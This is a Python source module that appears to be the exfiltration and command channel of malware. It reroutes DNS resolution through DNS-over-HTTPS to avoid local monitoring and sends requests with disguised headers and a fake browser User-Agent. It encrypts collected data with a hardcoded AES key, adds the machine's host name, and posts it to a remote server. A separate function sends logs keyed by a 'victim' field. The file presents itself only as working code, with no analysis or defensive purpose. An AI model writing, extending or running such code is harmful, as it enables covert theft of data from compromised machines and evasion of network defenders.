import json, base64, zlib, socket, time, threading, urllib.request
import requests
from requests.adapters import HTTPAdapter
from urllib3.util.retry import Retry
from Crypto.Cipher import AES
from Crypto.Random import get_random_bytes

_DOH = "https://cloudflare-dns.com/dns-query?name={}&type=A"
_orig = socket.getaddrinfo
_sess = None
A = {}

def _doh(hostname, port, family=0, type=0, proto=0, flags=0):
    try:
        req = urllib.request.Request(_DOH.format(hostname),
                                     headers={"Accept": "application/dns-json"})
        with urllib.request.urlopen(req, timeout=5) as r:
            for a in json.loads(r.read().decode()).get("Answer", []):
                if a.get("type") == 1:
                    return [(socket.AF_INET, socket.SOCK_STREAM, 6, "", (a["data"], port))]
    except Exception:
        pass
    return _orig(hostname, port, family, type, proto, flags)

def setup(args):
    global _sess, A
    A = args
    socket.getaddrinfo = _doh
    _sess = requests.Session()
    ad = HTTPAdapter(max_retries=Retry(total=3, backoff_factor=0.8,
                                       status_forcelist=[429, 500, 502, 503, 504]))
    _sess.mount("https://", ad); _sess.mount("http://", ad)

def headers():
    return {"X-Runtime-Env": "jre-embedded", "X-Edge-Cache-Revalidate": "stale-if-error",
            "X-Build-Key": A.get("key", ""),
            "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36",
            "Content-Type": "application/json"}

def post(ep, payload, timeout=30):
    try:
        return _sess.post(A["server"].rstrip("/") + ep, json=payload,
                          headers=headers(), timeout=timeout)
    except Exception:
        return None

def encrypt(payload):
    raw = zlib.compress(json.dumps(payload).encode(), 6)
    key = base64.urlsafe_b64decode(b"dK9mT3nR7xQ2pL8wF4jH6yB1cN5gA0sZ12345678abc=")[16:]
    nonce = get_random_bytes(12)
    ct, tag = AES.new(key, AES.MODE_GCM, nonce=nonce).encrypt_and_digest(raw)
    return base64.b64encode(nonce + tag + ct).decode()

def submit(args, payload):
    payload.setdefault("host", socket.gethostname())
    return post("/shard/submitData", {"blob": encrypt(payload)})

def log(args, msg):
    post("/shard/submitLogs", {"victim": args.get("victim", ""), "logs": [msg]})
